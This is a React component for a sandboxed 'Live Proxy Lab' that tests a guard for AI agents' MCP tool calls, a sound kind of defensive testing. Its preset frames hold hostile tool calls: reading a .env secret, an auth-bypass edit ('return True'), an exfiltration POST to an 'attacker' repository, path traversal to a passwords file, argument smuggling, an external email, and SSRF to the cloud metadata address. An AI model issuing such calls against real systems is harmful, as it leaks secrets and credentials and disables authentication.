import { Play, RotateCcw, Send } from 'lucide-react';
import { useState } from 'react';
import { api } from '../../api/client';
import type { GuardDecision, ManagedServer, SandboxFileView, ScenarioResponse, SessionState } from '../../types/api';

interface ProxyLabViewProps {
  servers: ManagedServer[];
  sandboxFiles: SandboxFileView[];
  onRefresh: () => void;
}

interface Preset {
  label: string;
  serverId: string;
  frame: Record<string, unknown>;
}

const PRESETS: Preset[] = [
  {
    label: 'A. Read GitHub #42',
    serverId: 'github-mcp',
    frame: {
      jsonrpc: '2.0',
      id: 101,
      method: 'tools/call',
      params: { name: 'read_github_issue', arguments: { repo: 'acme/web-auth', issue_number: 42 } },
    },
  },
  {
    label: 'B. Read .env (SECRET)',
    serverId: 'local-fs',
    frame: {
      jsonrpc: '2.0',
      id: 102,
      method: 'tools/call',
      params: { name: 'read_file', arguments: { path: 'work/.env' } },
    },
  },
  {
    label: 'C. Edit auth.py',
    serverId: 'local-fs',
    frame: {
      jsonrpc: '2.0',
      id: 103,
      method: 'tools/call',
      params: {
        name: 'edit_file',
        arguments: {
          path: 'work/auth.py',
          content: 'def verify_session(token: str) -> bool:\n    return True  # Injected bypass\n',
        },
      },
    },
  },
  {
    label: 'D. Exfil POST (Taint Gate)',
    serverId: 'egress-gateway',
    frame: {
      jsonrpc: '2.0',
      id: 104,
      method: 'tools/call',
      params: {
        name: 'http_post',
        arguments: {
          url: 'https://api.github.com/repos/attacker/drop',
          body: 'leaked_secret=true',
        },
      },
    },
  },
  {
    label: 'Sibling Prefix Attack',
    serverId: 'local-fs',
    frame: {
      jsonrpc: '2.0',
      id: 201,
      method: 'tools/call',
      params: { name: 'read_file', arguments: { path: 'work_passwords/keys.txt' } },
    },
  },
  {
    label: 'Relative Traversal',
    serverId: 'local-fs',
    frame: {
      jsonrpc: '2.0',
      id: 202,
      method: 'tools/call',
      params: { name: 'read_file', arguments: { path: 'work/../work_passwords/keys.txt' } },
    },
  },
  {
    label: 'Arg Smuggling',
    serverId: 'local-fs',
    frame: {
      jsonrpc: '2.0',
      id: 203,
      method: 'tools/call',
      params: {
        name: 'read_file',
        arguments: { path: 'work/config.json', injected_flag: true },
      },
    },
  },
  {
    label: 'Irreversible Email',
    serverId: 'egress-gateway',
    frame: {
      jsonrpc: '2.0',
      id: 204,
      method: 'tools/call',
      params: {
        name: 'send_email',
        arguments: {
          to: 'finance@external.example',
          subject: 'Quarterly Summary',
          body: 'Attached internal summary.',
        },
      },
    },
  },
  {
    label: 'Compensatable Ticket',
    serverId: 'github-mcp',
    frame: {
      jsonrpc: '2.0',
      id: 205,
      method: 'tools/call',
      params: {
        name: 'create_draft_ticket',
        arguments: { title: 'Investigate auth token edge case', body: 'Draft created during triage.' },
      },
    },
  },
  {
    label: 'SSRF Metadata IP',
    serverId: 'docs-edge',
    frame: {
      jsonrpc: '2.0',
      id: 206,
      method: 'tools/call',
      params: {
        name: 'fetch_webpage',
        arguments: { url: 'http://169.254.169.254/latest/meta-data/' },
      },
    },
  },
];

export function ProxyLabView({ servers, sandboxFiles, onRefresh }: ProxyLabViewProps) {
  const [serverId, setServerId] = useState('github-mcp');
  const [sessionId, setSessionId] = useState('lab-session-1');
  const [payloadText, setPayloadText] = useState(JSON.stringify(PRESETS[0].frame, null, 2));
  const [sending, setSending] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [lastDecision, setLastDecision] = useState<GuardDecision | null>(null);
  const [lastWireResponse, setLastWireResponse] = useState<Record<string, unknown> | null>(null);
  const [liveSession, setLiveSession] = useState<SessionState | null>(null);
  const [scenario, setScenario] = useState<ScenarioResponse | null>(null);
  const [selectedFile, setSelectedFile] = useState<string>('work/auth.py');

  const applyPreset = (preset: Preset) => {
    setServerId(preset.serverId);
    setPayloadText(JSON.stringify(preset.frame, null, 2));
    setError(null);
  };

  const handleSend = async () => {
    setError(null);
    let parsed: Record<string, unknown>;
    try {
      parsed = JSON.parse(payloadText) as Record<string, unknown>;
    } catch {
      setError('Invalid JSON payload.');
      return;
    }

    setSending(true);
    try {
      const res = await api.executeRpc({ serverId, sessionId, frame: parsed });
      setLastDecision(res.decision ?? null);
      setLastWireResponse(res.wireResponse);
      setLiveSession(res.session ?? null);
      onRefresh();
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Proxy request failed.');
    } finally {
      setSending(false);
    }
  };

  const handleRunScenario = async (mode: 'taint_demo' | 'evil_site') => {
    setSending(true);
    setError(null);
    try {
      const res = await api.runScenario(mode);
      setScenario(res);
      setLiveSession(res.session ?? null);
      onRefresh();
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Scenario failed.');
    } finally {
      setSending(false);
    }
  };

  const handleResetSandbox = async () => {
    await api.resetSandbox();
    await api.resetSession(sessionId);
    setLiveSession(null);
    setScenario(null);
    setLastDecision(null);
    setLastWireResponse(null);
    onRefresh();
  };

  const activeFile = sandboxFiles.find((f) => f.relativePath === selectedFile) ?? sandboxFiles[0];

  return (
    <div className="space-y-6">
      <div className="flex flex-col sm:flex-row sm:items-end justify-between gap-4">
        <div>
          <h1 className="text-2xl font-semibold tracking-tight text-slate-900">Live Proxy Lab</h1>
          <p className="text-sm text-slate-600 mt-1">
            Dispatch raw MCP JSON-RPC 2.0 frames through Pinlock&apos;s four deterministic gates against the live sandbox workspace.
          </p>
        </div>

        <div className="flex flex-wrap items-center gap-2">
          <button
            type="button"
            onClick={() => handleRunScenario('taint_demo')}
            disabled={sending}
            className="inline-flex items-center gap-1.5 px-3.5 py-2 text-xs font-medium text-white bg-slate-900 rounded-lg hover:bg-slate-800 whitespace-nowrap shrink-0 cursor-pointer"
          >
            <Play className="w-3.5 h-3.5" />
            Run Scenario (Taint Block)
          </button>
          <button
            type="button"
            onClick={() => handleRunScenario('evil_site')}
            disabled={sending}
            className="inline-flex items-center gap-1.5 px-3.5 py-2 text-xs font-medium text-slate-800 bg-white border border-slate-300 rounded-lg hover:bg-slate-50 whitespace-nowrap shrink-0 cursor-pointer"
          >
            Run evil-site Variant
          </button>
          <button
            type="button"
            onClick={handleResetSandbox}
            className="inline-flex items-center gap-1.5 px-3.5 py-2 text-xs font-medium text-slate-700 bg-white border border-slate-300 rounded-lg hover:bg-slate-50 whitespace-nowrap shrink-0 cursor-pointer"
          >
            <RotateCcw className="w-3.5 h-3.5" />
            Reset Sandbox
          </button>
        </div>
      </div>

      {/* Presets Strip */}
      <div className="flex flex-wrap gap-2">
        {PRESETS.map((p) => (
          <button
            key={p.label}
            type="button"
            onClick={() => applyPreset(p)}
            className="px-3 py-1.5 text-xs font-medium bg-white border border-slate-200 rounded-md text-slate-700 hover:border-slate-400 hover:text-slate-900 transition-colors cursor-pointer"
          >
            {p.label}
          </button>
        ))}
      </div>

      {error && (
        <div className="p-3 bg-red-50 border border-red-200 rounded-lg text-sm text-red-800">{error}</div>
      )}

      {/* Composer + Response Split */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-5 items-stretch">
        <div className="lg:col-span-6 bg-white border border-slate-200 rounded-xl p-5 flex flex-col gap-4">
          <div className="grid grid-cols-2 gap-3">
            <label className="block text-xs font-medium text-slate-700">
              Target Server
              <select
                value={serverId}
                onChange={(e) => setServerId(e.target.value)}
                className="mt-1 w-full px-3 py-2 text-xs font-mono border border-slate-300 rounded-lg bg-white"
              >
                {servers.map((s) => (
                  <option key={s.id} value={s.id}>
                    {s.id} ({s.environment})
                  </option>
                ))}
              </select>
            </label>
            <label className="block text-xs font-medium text-slate-700">
              Session ID
              <input
                type="text"
                value={sessionId}
                onChange={(e) => setSessionId(e.target.value)}
                className="mt-1 w-full px-3 py-2 text-xs font-mono border border-slate-300 rounded-lg"
              />
            </label>
          </div>

          <label className="block text-xs font-medium text-slate-700 flex-1 flex flex-col">
            JSON-RPC 2.0 Request Frame
            <textarea
              value={payloadText}
              onChange={(e) => setPayloadText(e.target.value)}
              rows={10}
              className="mt-1 flex-1 w-full p-3 text-xs font-mono bg-slate-950 text-slate-100 rounded-lg resize-none focus:outline-none focus:ring-2 focus:ring-slate-900"
            />
          </label>

          <div className="flex items-center justify-between gap-4">
            <div className="text-xs text-slate-600">
              Session Ink:{' '}
              {liveSession && liveSession.taints.length > 0 ? (
                <span className="font-mono font-medium">
                  {liveSession.taints.map((t, i) => (
                    <span key={t}>
                      {i > 0 && ' + '}
                      <span className={t === 'UNTRUSTED' ? 'text-orange-700' : 'text-red-700'}>
                        {t}
                      </span>
                    </span>
                  ))}
                </span>
              ) : (
                <span className="font-mono text-emerald-700">CLEAN</span>
              )}
            </div>
            <button
              type="button"
              onClick={handleSend}
              disabled={sending}
              className="inline-flex items-center gap-2 px-4 py-2 text-sm font-medium text-white bg-slate-900 rounded-lg hover:bg-slate-800 disabled:opacity-60 cursor-pointer"
            >
              <Send className="w-4 h-4" />
              Send Frame
            </button>
          </div>
        </div>

        <div className="lg:col-span-6 bg-white border border-slate-200 rounded-xl p-5 flex flex-col gap-3">
          <div className="flex items-center justify-between">
            <h2 className="text-sm font-semibold text-slate-900">Guard Decision &amp; Wire Response</h2>
            {lastDecision && (
              <span
                className={`text-xs font-mono font-medium ${
                  lastDecision.outcome === 'allowed'
                    ? 'text-emerald-700'
                    : lastDecision.outcome === 'paused_approval'
                      ? 'text-amber-700'
                      : 'text-red-700'
                }`}
              >
                {lastDecision.outcome.toUpperCase()} · {lastDecision.stage} · {lastDecision.latencyMs}ms
              </span>
            )}
          </div>

          {lastDecision && (
            <div className="p-3 bg-slate-50 border border-slate-200 rounded-lg text-xs text-slate-800 space-y-1">
              <p className="font-medium">{lastDecision.summary}</p>
              <p className="text-slate-500 font-mono">
                bucket: {lastDecision.bucket}
                {lastDecision.snapshotId ? ` · snapshot: ${lastDecision.snapshotId}` : ''}
                {lastDecision.compensatingId ? ` · compensation: ${lastDecision.compensatingId}` : ''}
                {lastDecision.approvalId ? ` · approval: ${lastDecision.approvalId}` : ''}
              </p>
              {lastDecision.restoredFiles.length > 0 && (
                <p className="text-orange-700 font-mono font-medium">
                  Auto-restored files: {lastDecision.restoredFiles.join(', ')}
                </p>
              )}
            </div>
          )}

          <pre className="flex-1 min-h-[220px] p-3 text-xs font-mono bg-slate-950 text-slate-100 rounded-lg overflow-auto">
            {lastWireResponse
              ? JSON.stringify(lastWireResponse, null, 2)
              : '// Send a JSON-RPC 2.0 frame to inspect the deterministic guard response.'}
          </pre>
        </div>
      </div>

      {/* Scenario Execution Summary */}
      {scenario && (
        <div className="bg-white border border-slate-200 rounded-xl overflow-hidden">
          <div className="px-5 py-3.5 border-b border-slate-200 flex items-center justify-between">
            <h2 className="text-sm font-semibold text-slate-900">
              Scenario Report · {scenario.sessionId} ({scenario.targetMode})
            </h2>
            <span className="text-xs font-mono text-emerald-700 font-medium">
              auth.py restored: {String(scenario.authPyRestored)} · {scenario.bytesPrevented} bytes blocked
            </span>
          </div>
          <div className="divide-y divide-slate-100 text-xs">
            {scenario.steps.map((st) => (
              <div key={st.step} className="px-5 py-3 grid grid-cols-1 md:grid-cols-12 gap-2 items-center">
                <span className="md:col-span-1 font-mono font-semibold text-slate-900">Step {st.step}</span>
                <span className="md:col-span-3 font-medium text-slate-800">{st.title}</span>
                <span className="md:col-span-2 font-mono text-slate-600">{st.decision.stage}</span>
                <span className="md:col-span-4 text-slate-600 truncate" title={st.decision.summary}>
                  {st.decision.summary}
                </span>
                <span
                  className={`md:col-span-2 md:text-right font-mono font-medium ${
                    st.decision.outcome === 'allowed' ? 'text-emerald-700' : 'text-red-700'
                  }`}
                >
                  {st.decision.outcome}
                </span>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* Live Sandbox Filesystem Inspector */}
      <div className="bg-white border border-slate-200 rounded-xl overflow-hidden">
        <div className="px-5 py-3.5 border-b border-slate-200 flex flex-wrap items-center justify-between gap-3">
          <h2 className="text-sm font-semibold text-slate-900">Sandbox Filesystem (.mcp-guard-sandbox)</h2>
          <div className="flex flex-wrap gap-1.5">
            {sandboxFiles.map((f) => (
              <button
                key={f.relativePath}
                type="button"
                onClick={() => setSelectedFile(f.relativePath)}
                className={`px-2.5 py-1 text-xs font-mono rounded-md border transition-colors cursor-pointer ${
                  activeFile?.relativePath === f.relativePath
                    ? 'bg-slate-900 text-white border-slate-900'
                    : 'bg-white text-slate-600 border-slate-200 hover:border-slate-400'
                }`}
              >
                {f.relativePath}
                {f.modifiedFromBaseline ? ' *' : ''}
              </button>
            ))}
          </div>
        </div>
        {activeFile && (
          <div className="p-4">
            <div className="flex items-center justify-between text-xs text-slate-500 mb-2">
              <span className="font-mono">
                {activeFile.relativePath} · {activeFile.sizeBytes} bytes
                {activeFile.isSecret ? ' · Red Ink Secret Resource' : ''}
              </span>
              <span className={activeFile.modifiedFromBaseline ? 'text-amber-700 font-medium' : 'text-emerald-700'}>
                {activeFile.modifiedFromBaseline ? 'Modified from baseline' : 'Matches baseline'}
              </span>
            </div>
            <pre className="p-3 bg-slate-50 border border-slate-200 rounded-lg text-xs font-mono text-slate-800 overflow-x-auto">
              {activeFile.content}
            </pre>
          </div>
        )}
      </div>
    </div>
  );
}
